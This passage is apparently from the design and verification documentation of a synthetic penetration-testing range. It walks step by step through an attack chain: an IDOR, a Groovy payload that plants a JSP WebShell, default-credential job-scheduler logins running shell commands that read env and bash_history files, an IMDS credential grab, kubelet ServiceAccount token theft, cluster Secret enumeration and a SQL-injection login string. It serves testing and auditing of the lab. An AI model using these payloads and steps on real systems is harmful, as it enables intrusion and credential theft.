receipt 格式统一含 `v/action/iat/exp/jti` 和 claims，默认 TTL 7200 秒。过期后的恢复
不是修改 `exp`：N09 重新认证读取；N22 在同一 Salt 会话补齐两项；N31 再调用拓扑；
N24 重做 fan-out；N25-7 重做 root 读取；N10 读取已归档订单续签。N11 的 300 秒
challenge 与这些两小时 receipt 是不同生命周期。

最终运营检查点应能串联：

1. Agent ELF 摘要及 token 来源；
2. Salt 8-minion 输出与 pillar、Dubbo 4/8 拓扑、Mycat 400000、root CN-400000 读取；
3. ARCHIVED 订单的 version、至少七条迁移审计及全部关联单号；
4. 六类输入各自 action/exp/jti/claims（Agent 为 key 来源说明）；
5. N27 exportId/evidenceAudit、ENC1 密文和正确解密上下文；
6. 至少保留缺证、伪证、普通 SQL、错钥四类负例结果。

## 9. 自动复核与文档边界

`verify/verify_chain.py` 是黑盒 golden + negative controls 的可执行参照，分五阶段
实现上述路径，凭据来自真实响应、立足文件和原生 ELF，不导入共享答案。订单迁移和
缺证循环会随起始状态改变实际检查数，因此以运行末尾的 `checks:` 输出为准。

- K8s：`CLOUDNATIVE_BASE=... CLOUDNATIVE_MODE=k8s python3 verify/verify_chain.py`
- 本地：先 `python3 dev/run_local.py start`，再使用 `CLOUDNATIVE_MODE=local`。
- 验证器会推进主订单并在目标服务内创建任务/执行合成命令；复核前应记录当前
  `status/version`，不要把它当作只读 scanner。
- 架构和不变量见 `docs/design.md`；区域与链路图见 `docs/topology.html`。
  `docs/agent/` 仅是阶段化简报，不能替代本文的端点、证据和恢复语义。

## 10. 实现派生的深度审计

### 10.1 执行约定与统一证据语义

以下步骤是**静态实现审计对应的可执行复现路径**，不是要求一次性运行有状态黄金链。`$BASE`
指唯一公网入口 N01；`P(method,url,headers,body)` 表示请求 N03
`/bi/uploads/cmd.jsp?action=proxy&url=<url 的 percent-encoding>`，HTTP method、业务 headers
和 body 原样交给该 WebShell 代理。N03 只接受 `http/https` 且目标为内部地址，删除所有入站
`X-CN-*` 和 forwarding headers，再添加 `X-CN-Internal-Service: webshell` 及对应 HMAC。
N08 的裸 TCP 操作在 GLUE 命令中调用 `/common/zkclient.py`、`/common/dubboclient.py`、
`/common/mysqlclient.py`；HTTP 操作也可由 N08 直接发起。不得把客户端自报的
`X-Real-IP`、`Forwarded` 或 `X-CN-*` 当作立足点证明。

每个 CN 步骤均记录“请求、材料/校验、状态/产物、证据/审计、负例/恢复、源码”。其中
“无 receipt”表示该跳只建立会话、文件或完成位，不表示可以省略后续证据。所有
`body.signature` receipt 都由 `services/common/evidence.py` 的 `issue()/verify()` 处理：
URL-safe Base64 去 padding，HMAC-SHA256 只签 `body` 字符串；payload 固定含
`v=1/action/iat/exp/jti`，默认 `exp-iat=7200` 秒。消费者先验 HMAC，再解码，再检查
action/v、exp 和精确 claims。实现**不校验未来 iat、不保存或消费 jti**，所以有效期内可重放；
jti 只用于终局审计关联，修改 payload、exp 或 claims 都会使签名失效。

### 10.2 公网入口到共享 N03 立足点（CN-01—CN-06）

### CN-01 公网活动 IDOR 取得员工材料

- **请求**：公网客户端经 N01 到 N10，`GET $BASE/marketing/api/activity/2024autumn/winners`；N01
  清洗 forwarding/`X-CN-*` 后按 socket peer 重建 `X-Real-IP/X-Forwarded-For/X-CN-Edge-Proof`。
- **材料/校验**：活动 ID 来自 `GET /marketing/api/activities`；N10 只检查活动存在，不要求登录，
  返回 `WINNERS`，其中员工行给出后续门户手机号，主活动/调试配置给出主订单和 Nacos 地址。
- **状态/产物**：无服务端写状态；产物为员工手机号、主订单 `EC20261018000001`、N06/N03 地址。
- **证据/审计**：无 receipt；这是公网信息暴露，不是内部立足点，N10 的公开活动路由不经过
  `foothold_source_ok()` 的 ops gate。
- **负例/恢复**：未知活动返回 404 `ACTIVITY_NOT_FOUND`；先读活动列表再选有效 ID，不能伪造
  forwarding header 把本步变成内网请求。
- **源码**：`services/n01-ingress/app.py:27-45,62-91`（`ROUTES/_proxy`）；
  `services/n10-marketing/app.py:38-64,257-274`（`do_GET`）。

### CN-02 SMS 测试构建回显并建立门户会话

- **请求**：公网到 N03，先 `POST $BASE/api/auth/sms/send`，JSON `{"phone":"<CN-01 员工手机号>"}`；
  再 `POST /api/auth/sms/login`，JSON `{"phone":...,"code":"<debug 回显验证码>"}`。
- **材料/校验**：send 仅匹配 `1\d{10}`，验证码由 `sms_code(phone)` 确定性派生并直接在 debug
  字段回显；login 先比较 code，再要求 phone 等于唯一员工手机号，顺序不能颠倒理解为任意号码可登录。
- **状态/产物**：`TOKENS` 从无该映射到 `token→phone`；返回 Bearer token 和声明的
  `expiresIn=86400`，但 `_authed()` 同时接受同一确定性员工 token，且不检查该声明 TTL。
- **证据/审计**：N03 签发的是门户会话，不是 receipt；后续 BI、WebShell 文件写都复用此 Bearer
  身份。审计应保存两次响应和 token 来源，不保存 Flag。
- **负例/恢复**：格式错误为 400，错 code 为 401，非员工号为 403；重新 send/login 即可，进程重启后
  可重新派生并登录，不依赖旧内存会话。
- **源码**：`services/n03-portal/app.py:269-274,338-377`（`_authed/do_POST`）；
  `services/common/cnconst.py:61-69`（`sms_code/portal_token`）。

### CN-03 BI Groovy 写入 WebShell 并执行命令

- **请求**：公网到 N03，`POST $BASE/bi/api/report/exec`，`Authorization: Bearer <CN-02 token>`，
  JSON `{"reportId":"adhoc","groovy":"new File(\"cmd.jsp\").write(\"...\");Runtime.getRuntime().exec(\"id\")"}`。
- **材料/校验**：先要求门户 token；`run_groovy()` 依次识别文件写、文件读和命令正则。相对路径
  写入 `WEBROOT`，命令交给 `sh -c`，单命令 20 秒超时；它不是完整 Groovy 引擎，审计 payload
  必须匹配实现的语法。
- **状态/产物**：文件系统从 `cmd.jsp` 不存在到存在于 WebRoot；响应含 `status/output/reportId/
  engine/finishedAt`，命令 stdout/stderr 进入 output。可先 `new File("cmd.jsp").write("audit")`
  再验证上传路由。
- **证据/审计**：无 receipt；文件是共享立足点的持久产物。审计记录写入路径、返回 output 和后续
  `GET /bi/uploads/cmd.jsp?cmd=id`，而不是把 BI 数据集预览当作封存数据。
- **负例/恢复**：无 token 为 401；无法识别的 Groovy 只返回静态提示，非零命令为 `PARTIAL`，超时为
  `ERROR`。用受支持正则重写文件即可恢复；WebShell 名不能含 `/` 或 `..`。
- **源码**：`services/n03-portal/app.py:200-251,321-322,338-377,399-431`
  （`run_groovy/do_POST/_upload`）。

### CN-04 N03 WebShell 成为受信 HTTP 内网代理

- **请求**：从公网经 N03 文件到任意内部 HTTP 服务，`P(GET,http://n23-switch.ops.svc:8093/arp)`；
  写命令则 `GET $BASE/bi/uploads/cmd.jsp?cmd=<percent-encoded command>`。
- **材料/校验**：上传路由先要求文件存在；proxy 要求 `.jsp/.jspx`，URL 必须存在且 scheme 为
  http/https。`169.254.169.254` 映射 N16，其他目标须通过 `is_internal_host()`；转发时剥离
  hop/forwarding/`X-CN-*`，再签 `webshell` 内部身份。
- **状态/产物**：无新业务状态；攻击者能力从“公网 BI RCE”变为“N03 来源的内部 HTTP 请求”。
  响应状态、body、`Set-Cookie/Location` 被中继。
- **证据/审计**：签发者 N03→各内部消费者的精确绑定是 service=`webshell`、
  `HMAC(INTERNAL_PROXY_SECRET,"webshell")`；消费者 `foothold_source_ok()` 验签，无签名且带
  forwarding header 的请求被拒绝。
- **负例/恢复**：缺 url/坏 scheme 为 400，外网目标为 403，非 JSP proxy 为 403，上游异常为 502；
  改用内部 DNS 名、有效上传文件和正确 percent-encoding，不能靠自造 `X-CN-Internal-Auth` 恢复。
- **源码**：`services/n03-portal/app.py:394-470`（`_upload/_proxy_request`）；
  `services/common/cnconst.py:272-324`（`internal_auth_headers/foothold_source_ok/is_internal_host`）。

### CN-05 N03→N02→N04 读取受保护 httptrace

- **请求**：N03 立足点到 N02，`P(GET,http://n02-waf.dmz.svc:81/api/gw/actuator/httptrace)`；
  审计 WAF 判定可再 `P(GET,http://n02-waf.dmz.svc:81/waf/audit)`。
- **材料/校验**：N02 对 protected path 先要求有效内部签名且**不是** N01 edge 请求，记录 ALLOW；
  然后剥离 `X-CN-*`/forwarding，添加独立 `X-CN-WAF-Proof=HMAC(WAF_SECRET,"scg-actuator")`。
  N04 对 actuator 再验该 proof，最后返回 `TRACE`。
- **状态/产物**：N02 `AUDIT` 追加一条 ALLOW；N04 业务状态不变，响应给出 httptrace 中的内部资料。
- **证据/审计**：N03 的 webshell proof 与 N02 的 WAF proof 是两个不同身份域；N04 不接受前者替代
  后者。审计同时保存 N02 socketPeer/internalIdentity/action 与 N04 trace 响应。
- **负例/恢复**：公网直接请求 actuator 在 N02 为 403 BLOCK；绕过 N02 从 N03 直接打 N04 actuator
  为 403 `WAF_PROOF_REQUIRED`。恢复路径是 N03→N02，不是伪造 proof。
- **源码**：`services/n02-waf/app.py:36-51,60-101`（`_edge_ok/_internal_ok/_handle/_forward`）；
  `services/n04-scg/app.py:136-140,192-200,298-316`（`_waf_ok/_route/_actuator`）。

### CN-06 N03/N04 到 N16 的 IMDSv1 STS 材料

- **请求**：优先 N03 `P(GET,http://169.254.169.254/latest/meta-data/iam/security-credentials/)`，
  再对返回角色 `P(GET,http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>)`；
  另一入口是公网 `GET $BASE/api/gw/forward?url=<percent-encoded 同一路径>`。
- **材料/校验**：N03 特判 link-local 到 N16；N04 forward 先要求 URL、http/https，再要求 hostname
  精确等于 `169.254.169.254`，之后以 webshell 内部身份转发。N16 对 GET 不强制 IMDSv2 token，
  角色端点返回 [REDACTED_CREDENTIAL]/SecretAccessKey/Token。
- **状态/产物**：只更新 N16 响应里的 `LastUpdated/Type`，无业务写状态；保存角色名和三字段 STS
  JSON，供 CN-29 使用。
- **证据/审计**：无 receipt；STS 是会话登录材料，不是 N13 role-bind token，也不是 evidence。
  审计保留 role ARN/路径和 N04 requestId（若走 SCG）。
- **负例/恢复**：N04 非 IMDS 主机为 403 `FORWARD_RESTRICTED`，错误角色为 404；从角色索引重新
  读取。`PUT /latest/api/token` 虽返回随机值，但 GET 不需要它。
- **源码**：`services/n03-portal/app.py:434-470`（`_proxy_request`）；
  `services/n04-scg/app.py:318-343`（`_forward`）；`services/n16-metadata/app.py:97-147`
  （`do_GET/do_PUT`）。

### 10.3 N08 裸 TCP 立足点与 N06 控制面（CN-07—CN-14）

### CN-07 N03→N23 全网扫描定位调度与协议面

- **请求**：N03 `P(GET,http://n23-switch.ops.svc:8093/scan?cidr=10.20.10.0/24)`，再按结果对
  `10.20.30.0/24`、`10.20.40.0/24` 扫描；补充 `/ovs/dump-flows`、`/frr/neighbors`。
- **材料/校验**：N23 先验内部来源，再要求 `host` 或 `cidr`，用 `ip_network(strict=False)` 解析；
  返回真实节点指纹与无价值 DHCP lease 的混合结果。
- **状态/产物**：无写状态；形成 N07:8082、N08:9999/22、N28:2181、N31:20880、N24:8066 等目标表。
- **证据/审计**：无 receipt；审计保留 scan target、up 数、每个命中 banner，避免把节点名单当成
  已利用证明。
- **负例/恢复**：缺 target 或坏 CIDR 为 400；修正查询参数。扫描只提供情报，不授予任何后续会话。
- **源码**：`services/n23-switch/app.py:41-80,115-123,160-202`（`SCAN_FP/_scan_host/do_GET`）。

### CN-08 N03→N07 默认调度账号登录

- **请求**：N03 `P(POST,http://n07-xxljob.app.svc:8082/xxl-job-admin/login)`，
  `Content-Type: application/x-www-form-urlencoded`，body `userName=<默认调度用户>&password=<默认密码>`。
- **材料/校验**：材料来自 N07 默认账号配置及 N08 历史/环境情报；N07 先验内部来源，再比较
  `XXL_USER/XXL_PASS`，成功生成 `XJ...` SID 并写入 `SESSIONS`。
- **状态/产物**：`SESSIONS` 从缺失到 `sid→user`；响应 `Set-Cookie: XXLJOBSESSIONID=<sid>`。
- **证据/审计**：无 receipt；后续 add/trigger/log 都以该 cookie 为会话绑定。保存 Set-Cookie 和
  login code=200，而非只保存页面标题。
- **负例/恢复**：错误账号仍 HTTP 200 但 body code=500；无 cookie 的后续接口也 code=500
  `not logged in`。重新登录并完整中继 cookie。
- **源码**：`services/n07-xxljob/app.py:84-94,145-170`（`_session_user/do_POST`）。

### CN-09 N07 创建包含 N08 命令的 GLUE 任务

- **请求**：N03 `P(POST,http://n07-xxljob.app.svc:8082/xxl-job-admin/jobinfo/add)`，带 CN-08 cookie，
  表单至少含 `jobDesc=audit&executorHandler=&glueType=GLUE_GROOVY&scheduleType=CRON&
  scheduleConf=0 0 * * * ?&author=audit&glueSource=["bash","-c","id; cat /state/xxl-job/env"]`
  （实际路径按 N08 `STATE/HOME` 环境调整）。
- **材料/校验**：N07 先验 cookie；`jobinfo/add` 不审查 GLUE 内容，锁内递增 job counter，保存
  glueSource 和调度字段。
- **状态/产物**：`JOBS` 从无到 `jobId→任务`；响应 content 是新 jobId。此时尚未在 N08 执行。
- **证据/审计**：无 receipt；审计记录 jobId、glueSource 摘要和创建者，明确 add 与 trigger 是两个
  不同安全转换。
- **负例/恢复**：无会话为 code=500；若任务内容需修正，用同会话 `POST /xxl-job-admin/jobinfo/update`
  带 `id` 和新 `glueSource`，不必伪造执行日志。
- **源码**：`services/n07-xxljob/app.py:169-194`（`do_POST` add/update）。

### CN-10 触发 N07→N08，读取真实 GLUE 日志

- **请求**：N03 `P(POST,http://n07-xxljob.app.svc:8082/xxl-job-admin/jobinfo/trigger)`，cookie 同前，
  body `id=<CN-09 jobId>`；随后轮询 `GET /xxl-job-admin/joblog/logDetail?id=<logId>`。
- **材料/校验**：N07 验会话和 jobId，分配 logId，后台以 `XXL_JOB_ACCESS_TOKEN` 调 N08 `POST /run`，
  JSON 含 `jobId/logId/glueType/glueSource`。N08 先精确比较 token，再解析三种命令正则并真实
  `sh -c`；结果写入日志文件，N07 保存返回 log/status/triggerTime。
- **状态/产物**：N07 `LOGS[logId]` 从不存在到完成；N08 新增 `<STATE>/xxl-job/logs/<jobId>.log`，
  响应/日志含 stdout/stderr。N08 由此成为可执行裸 TCP 客户端的共享立足点。
- **证据/审计**：N07→N08 的绑定是 `XXL_JOB_ACCESS_TOKEN`，不是 internal proxy receipt；审计需同时
  保存 logId、N07 logDetail 和 N08 文件路径。
- **负例/恢复**：错 job 为 code=500；N08 token 错为 code=500；暂时查询不到日志时重查 pageList/
  logDetail。命令 30 秒超时返回 `[timeout]`，修改 GLUE 后重新 trigger 会生成新 logId。
- **源码**：`services/n07-xxljob/app.py:62-81,122-140,195-209`（`dispatch_glue/logDetail/trigger`）；
  `services/n08-executor/app.py:173-179,249-278`（`_run/do_POST`）。

### CN-11 N08 文件材料固化第二立足点

- **请求**：在 CN-09/CN-10 的 GLUE 中执行 `cat <STATE>/xxl-job/env; cat <HOME>/.bash_history;
  cat <HOME>/notes/network-map.txt; cat <STATE>/var/lib/cloud/instance/user-data.txt`，必要时用
  `find` 先定位 STATE/HOME；结果经 N07 logDetail 返回。
- **材料/校验**：N08 `_plant()` 预先写入 env、history、notes、cloud-init、authorized_keys；env 明含
  Nacos 地址/用户/密码和 XXL token，cloud-init 指向 IMDS。文件读取本身不再做应用鉴权，前提是已通过
  N07→N08 token gate。
- **状态/产物**：读操作无状态变化；产物为 N06 凭据、内部地址、SSH/部署线索。若取得私钥且 sshd
  启用，可建立 SSH 持久入口，但主链不依赖它。
- **证据/审计**：无 receipt；审计把每份材料的实际文件路径与 logId 对应，禁止把 common 常量当
  运行时秘密来源。
- **负例/恢复**：路径猜错只会得到 shell 错误；先 `pwd; env; ls` 定位，再读取。文件缺失不阻断 N06
  以外的最终证据，但 N06 凭据须从真实环境/响应取得。
- **源码**：`services/n08-executor/app.py:105-170`（`XXL_ENV/_plant`）及 `:249-278`（`do_POST`）。

### CN-12 N03/N08→N06 登录取得访问 token

- **请求**：N03 `P(POST,http://n06-nacos.app.svc:8848/nacos/v1/auth/users/login)`，表单
  `username=<CN-11 NACOS_USER>&password=<CN-11 NACOS_PASSWORD>`；N08 可直接发同样请求。
- **材料/校验**：N06 先验内部来源；显式拒绝 disabled 默认 `nacos/nacos`，再精确比较服务账号，
  返回确定性 `NACOS_TOKEN`。token 可用 query `accessToken`、Bearer 或 Basic 用户密码消费。
- **状态/产物**：无新服务端会话 map；响应含 accessToken、声明 `tokenTtlSeconds=18000`、
  `globalAdmin=true`。实现没有 token 时间戳或到期检查。
- **证据/审计**：N06 token→N06 配置/服务读取及 N10 实时 introspection；它不是签名 receipt，
  不带可验证 exp/jti。
- **负例/恢复**：默认账号和其他错误账号均 403；重新使用 CN-11 材料登录。不要把 18000 当成强制
  TTL，也不要用匿名请求替代 token。
- **源码**：`services/n06-nacos/app.py:152-182,190-229`（`_token_ok/_login/do_GET`）；
  `services/n08-executor/app.py:119-126`（`XXL_ENV`）。

### CN-13 N06 配置读取取得数据库/业务材料

- **请求**：N03 `P(GET,http://n06-nacos.app.svc:8848/nacos/v1/cs/configs?accessToken=<token>)`
  列配置，再逐项 `GET /nacos/v1/cs/configs?dataId=<dataId>&group=DEFAULT_GROUP&tenant=prod&
  accessToken=<token>`。
- **材料/校验**：N06 先验来源，再由 `_token_ok()` 验 token；无 dataId 返回索引，有 dataId 必须存在，
  配置正文以 text/plain 返回。实际材料包括 Mycat/分片账号、履约运营账号及相关拓扑，按索引领取。
- **状态/产物**：只读，无状态变化；保存 dataId→正文映射，后续 N10 admin、N24 等只引用实际配置项。
- **证据/审计**：无新 receipt；N06 是材料签发者，N10/N24 是不同消费者，各自重新认证，不能将
  配置文本冒充 N09/N22/N24 的操作证据。
- **负例/恢复**：无/错 token 为 403 authentication required；未知 dataId 为 404；先重新登录并列索引。
- **源码**：`services/n06-nacos/app.py:228-265`（`do_GET` configs）及 `:152-165`（`_token_ok`）。

### CN-14 N06 服务发现与 introspection 边界负例

- **请求**：N03 `P(GET,http://n06-nacos.app.svc:8848/nacos/v1/ns/service/list?pageNo=1&pageSize=100&
  accessToken=<token>)`，再 `GET /nacos/v1/ns/instance/list?serviceName=<dom>&accessToken=<token>`。
  边界负例用 N03 直接 `GET /nacos/v1/auth/introspect?accessToken=<token>`。
- **材料/校验**：服务发现要求有效 token；实例接口再要求 serviceName 已注册。introspection 在 token
  检查**之前**要求 `X-CN-Internal-Service: fulfillment-ops`，因此 webshell 直接调用为 403。
- **状态/产物**：服务发现无写状态；直接 introspection 负例无状态变化。合法内省只能由 N10 发起，
  其结果见 CN-23。
- **证据/审计**：N10→N06 的合法请求使用 fulfillment-ops HMAC 和 Bearer token；N06→N10 返回
  `active:true`、`scope:[service:read,config:read]`、`subject:fulfillment-control-plane`。无效 token
  在身份正确时返回 HTTP 200 `active:false`，不是 401。
- **负例/恢复**：未知 service 为 404；webshell 身份直接内省为 403。恢复不是手工添加
  `X-CN-Internal-Service`，而是让 N10 `_nacos_active()` 实时调用。
- **源码**：`services/n06-nacos/app.py:218-252`（introspection/service routes）；
  `services/n10-marketing/app.py:98-112`（`_nacos_active`）。

### 10.4 FLAG1：kubelet 到 cluster-admin Secret（CN-15—CN-18）

### CN-15 N03→N05 未认证 kubelet Pod 清单

- **请求**：N03 `P(GET,http://n05-kubelet.app.svc:10250/pods)`。
- **材料/校验**：N05 只做内部来源检查，`/pods` 不要求 Bearer；从 items 选择 `ops/ops-toolbox-0`
  和容器 `toolbox`，其 spec 显示 ServiceAccount 与 token 挂载路径。
- **状态/产物**：无写状态；产物为精确 namespace/pod/container 和 SA_PATH。
- **证据/审计**：无 receipt；保存 Pod spec 的 serviceAccountName、volumeMount 和容器名，作为 CN-16
  路径依据。
- **负例/恢复**：公网直接请求因 forwarding header 为 403；经 N03 重试。Pod 名必须来自当前 `/pods`，
  不能凭节点名猜测。
- **源码**：`services/n05-kubelet/app.py:44-79,135-161`（`PODS/KubeletHandler.do_GET`）。

### CN-16 kubelet /run 读取 ServiceAccount token

- **请求**：N03 `P(POST,http://n05-kubelet.app.svc:10250/run/ops/ops-toolbox-0/toolbox)`，
  `Content-Type: text/plain`，body `cat /var/run/secrets/kubernetes.io/serviceaccount/token`。
- **材料/校验**：N05 先验内部来源，再依次校验 namespace 白名单、pod 存在；container 名只参与路由
  形状，不另做容器鉴权。命令真实执行；token 文件不存在时 `_run_cmd()` 对此精确路径透明返回 TOKEN。
- **状态/产物**：无集群对象写状态；stdout 是 SA Bearer token，能力从 kubelet 执行升级为 apiserver
  认证材料。
- **证据/审计**：无 receipt；审计保存 /run 路径、命令和 token 来源，token 本身按秘密处理。
- **负例/恢复**：未知 ns/pod 为 404；`/exec/...` 只返回需要 websocket 的 400，恢复使用 `/run`，不是
  伪造 Upgrade header。
- **源码**：`services/n05-kubelet/app.py:103-118,163-179`（`_run/_run_cmd/do_POST`）。

### CN-17 SA→apiserver RBAC 与全命名空间 Secret 遍历

- **请求**：N03 `P(GET,http://n05-kubelet.app.svc:6443/apis/rbac.authorization.k8s.io/v1/clusterrolebindings)`，
  `Authorization: Bearer <CN-16 SA>`；随后同 header `GET /api/v1/secrets`，或精确读取
  `/api/v1/namespaces/kube-system/secrets/crown-jewel`。
- **材料/校验**：apiserver 先验内部来源，再要求 Authorization 精确等于派生 SA token；RBAC 响应证明
  `lab-receiver-admin→cluster-admin` 和 SA subject。Secret 路由随后按 namespace/name 查合成对象。
- **状态/产物**：无对象修改；产物为 RBAC 绑定与 Base64 `data` 的 SecretList/Secret。
- **证据/审计**：SA token 是 N05 派生 Bearer，不是 receipt；审计记录 clusterrolebinding、请求路径和
  Secret metadata，避免在报告中展开秘密值。
- **负例/恢复**：无/错 Bearer 为 401 Status；未知 ns/name 为 404。重新 /run 取 token，先读 RBAC 再读
  Secret，匿名 `/api/v1/secrets` 不能绕过。
- **源码**：`services/n05-kubelet/app.py:189-217,245-275`（`ApiHandler._authed/do_GET`）；
  `services/common/cnconst.py:95-108`（SA token 派生）。

### CN-18 crown-jewel Base64 解码形成 FLAG1 审计包

- **请求**：对 CN-17 的 `crown-jewel.data` 仅做客户端 Base64 解码；若需重取，重复精确 GET，不改变
  服务端状态。
- **材料/校验**：Secret 对象由 `_secret_obj()` 将每个值 Base64 编码；审计应核对 kind、namespace、
  name、type 和解码字段，而非把 Base64 字符串当 Flag。
- **状态/产物**：无写状态；产物为 FLAG1 及其 Secret 元数据、SA/RBAC 来源链。本文不转录答案。
- **证据/审计**：没有额外 receipt；完整链是 N03 webshell 身份→N05 kubelet /run→SA Bearer→N05
  apiserver cluster-admin→crown-jewel。
- **负例/恢复**：解码失败说明取错字段或重复编码，重新获取 `data` 并只解码一层；FLAG1 不授予
  N10/N27 任何 evidence。
- **源码**：`services/n05-kubelet/app.py:82-100,245-264`（`_secret_obj/_b64data/secret routes`）。

### 10.5 FLAG2：Kafka 三门下载、CN1 与终端（CN-19—CN-28）

### CN-19 N08 裸 TCP 读取 ZooKeeper /database/config

- **请求**：在 N08 GLUE 执行 `python3 /common/zkclient.py n28-zookeeper.app.svc 2181 \
  'get /database/config' 'get /database/mycat' 'get /database/mysql-crm-shard7'`。
- **材料/校验**：zkclient 对 `get ...` 使用换行 zkcli-lite；N28 无认证，`_dispatch()` 要求 znode
  精确存在。`/database/config` 返回 Kafka admin 用户/密码和 sealedTopics；其他 znode 给 Mycat/分片材料。
- **状态/产物**：无写状态；产物经 N08 日志文件和 N07 logDetail 返回，保存 znode→JSON/JDBC 映射。
- **证据/审计**：无 receipt；ZK 只是秘密材料源，Kafka admin 必须在 N09 再认证。
- **负例/恢复**：不存在路径返回 `NoNodeException`；先 `ls /database` 再 get。四字母命令与 get 的
  wire 格式不同，不要把 `srvr` 当 znode 路径。
- **源码**：`services/common/zkclient.py:16-35`（`run`）；
  `services/n28-zookeeper/app.py:60-82,156-213`（`ZNODES/ZKHandler`）。

### CN-20 N03→N09 认证读取 sealed topic/order 并签 receipt

- **请求**：N03 `P(GET,http://n09-kafka.app.svc:8084/topics/fulfillment-ops-sealed)`，
  `Authorization: Basic base64(<CN-19 kafka_admin_user>:<kafka_admin_pass>)`；也可使用 query
  `adminUser/adminPass`，但审计优先 Basic。
- **材料/校验**：N09 先验内部来源、topic 存在，再对 sealed topic 验 Kafka admin Basic/query；
  成功后同时附 `lastRecord` 和 receipt。`lastRecord` 提供 N10 管理员材料及主 orderId。
- **状态/产物**：无前置完成位；每次认证读取直接生成新 jti。产物为 topic 记录、N10 admin 材料和
  `sealedReceipt`。
- **证据/审计**：签发者 N09→消费者 N10；action=`fulfillment-sealed-read`，密钥域
  `CN_FULFILLMENT_EVIDENCE_SECRET`，精确 claims `topic=fulfillment-ops-sealed`、
  `orderId=EC20261018000001`，默认 7200 秒。保存 topic、lastRecordAt、receipt payload/jti。
- **负例/恢复**：无/错 admin 为 401，未知 topic 为 404；从 ZK 重取材料并重新读取。过期或 claims
  不符时重新执行本步，不能手工改 receipt。
- **源码**：`services/n09-kafka/app.py:75-84,87-101,119-153`（`SAMPLES/_admin_ok/do_GET`）。

### CN-21 support 会话与 admin 会话分权验证

- **请求**：N03 `P(POST,http://n10-marketing.app.svc:8085/marketing/api/login)`，JSON 使用 CN-13
  Nacos 配置获得的 support 用户材料；再以 CN-20 `lastRecord` 管理员材料登录。也可单独验证 SQLi：
  JSON `{"username":"fulfillment_admin' or '1'='1' -- ","password":"anything"}`。
- **材料/校验**：N10 对 ops path 先验内部来源；`_sql_login()` 先识别带注释的布尔 SQLi，再识别
  `known-user--`，最后才比较正常密码。登录创建随机 OPS token，角色来自服务端 `MKT_USERS`，
  客户端不能声明 role。
- **状态/产物**：`MKT_SESSIONS` 各新增 `token→{user,role,name,ts,authMethod}`；support 为 user，
  管理员为 admin。`_session()` 实际检查 7200 秒年龄。
- **证据/审计**：两个会话都不是 receipt；support 可以读 OMS，admin 才能 transitions/download。
  审计保存 authMethod 和 role，证明 SQLi/admin 仅是下载三门之一。
- **负例/恢复**：错误登录 401；support 调 admin/download 为 403 `ADMIN_REQUIRED`；会话过期重新
  登录。SQLi 只替代管理员密码，不替代 N06/N09 证据。
- **源码**：`services/n10-marketing/app.py:29-36,79-89,131-150,293-315`
  （`MKT_USERS/_sql_login/_session/_admin/login`）。

### CN-22 下载前分别固定 admin、缺证和 Nacos 负例

- **请求**：使用 admin Bearer，N03 `P(GET,http://n10-marketing.app.svc:8085/marketing/api/v1/agent/download)`；
  第一轮不带证据 headers，第二轮只带 `X-Nacos-Token`，第三轮带无效 token 和有效
  `X-Kafka-Receipt`。
- **材料/校验**：实际顺序是 `_admin()`（先会话 401、再角色 403）→两个 header 存在性（缺一 428）
  →N10 实时 N06 introspection（失败 403）→Kafka receipt 验签（失败 403）→ELF。不能调换顺序
  推断错误码。
- **状态/产物**：所有负例均无文件输出、无完成位；N06 合法内省是一次实时子请求，不缓存 active。
- **证据/审计**：N10→N06 使用 fulfillment-ops 内部 HMAC；N06→N10 要求 active 为布尔 true 且
  scope 包含 `service:read`。N09 receipt 尚未在无效 Nacos 负例中消费，因为顺序先到 Nacos。
- **负例/恢复**：缺任一 header 为 428 `RESEARCH_EVIDENCE_REQUIRED`；Nacos 失败为 403
  `NACOS_EVIDENCE_INVALID`；恢复分别为补齐两 header、重新 N06 登录。support+两个有效证据仍在第一门
  被拒。
- **源码**：`services/n10-marketing/app.py:98-112,141-184`（`_nacos_active/_admin/_agent_download`）；
  `services/n06-nacos/app.py:218-227`（introspection）。

### CN-23 三门齐全下载 ELF

- **请求**：N03 `P(GET,http://n10-marketing.app.svc:8085/marketing/api/v1/agent/download)`，headers
  `Authorization: Bearer <admin OPS>`、`X-Nacos-Token: <CN-12 token>`、
  `X-Kafka-Receipt: <CN-20 sealedReceipt>`。
- **材料/校验**：按 CN-22 顺序重新全部执行；N10 用 fulfillment evidence 密钥验 action、topic、
  orderId 和 exp，通过后才读取内存 `AGENT_BINARY`。下载响应不返回 Agent token。
- **状态/产物**：无服务端完成位；客户端保存 `fulfillment-agent-linux-amd64`，响应
  `Content-Type: application/octet-stream`、`X-Agent-Protocol: CN1-Challenge-SHA256`。
- **证据/审计**：N09→N10 的精确绑定同 CN-20；N06 token 只做实时身份/scope 证明，不进入 Kafka
  receipt。审计记录 ELF SHA-256、长度、下载响应头和两门材料来源。
- **负例/恢复**：Kafka 伪造/过期/错 topic/order 为 403 `KAFKA_EVIDENCE_INVALID`；回 N09 重签。
  N11 `/agent/download/...` 永远 403，恢复仍是本步，不是换 controller 路径。
- **源码**：`services/n10-marketing/app.py:152-184,287-288`（`_serve_binary/_agent_download`）；
  `services/n11-agentctl/app.py:89-97`（下载拒绝路由）。

### CN-24 原生 ELF 重建 token 与计算 CN1

- **请求**：在审计主机对下载文件执行 `chmod +x` 后先 `./fulfillment-agent-linux-amd64 --version`，
  再仅对 CN-25 获得的 32 位小写 hex challenge 执行 `./fulfillment-agent-linux-amd64 --handshake <challenge>`。
- **材料/校验**：ELF 内 `credential()` 对 18 个混淆字节逐字节 XOR `((0x5a+i*17)&255)` 重建 token；
  challenge 必须恰好 32 个 `[0-9a-f]`。精确公式为
  `response=sha256(challenge+":"+token).hexdigest()`。
- **状态/产物**：无服务端状态变化；stdout 产生 protocol、token、64 hex response。N10 运行时优先读取
  `/opt/cloud-native/agent-linux-amd64`，专用镜像包含 ELF，N03/N08 文件材料不能替代它。
- **证据/审计**：Agent token 是 N11/N12 共享认证秘密和 N27 ENC1 key，不是 receipt；审计保存 ELF
  摘要、protocol/version 和计算过程，秘密值不写入报告。
- **负例/恢复**：缺参数、非 handshake 或 challenge 格式错误退出 2；重新从 N11 取合法 challenge。
  `strings` 看不到明文不构成下载旁路，必须取得并运行/逆向同一 ELF。
- **源码**：`services/n10-marketing/agent.c:33-40`（`credential/challenge_ok/main`）；
  `services/n10-marketing/agentbin.py:6-10`（二进制选择）；
  `services/n10-marketing/Dockerfile:1-2`（镜像制品）。

### CN-25 N03→N11 申请 challenge 并列出终端

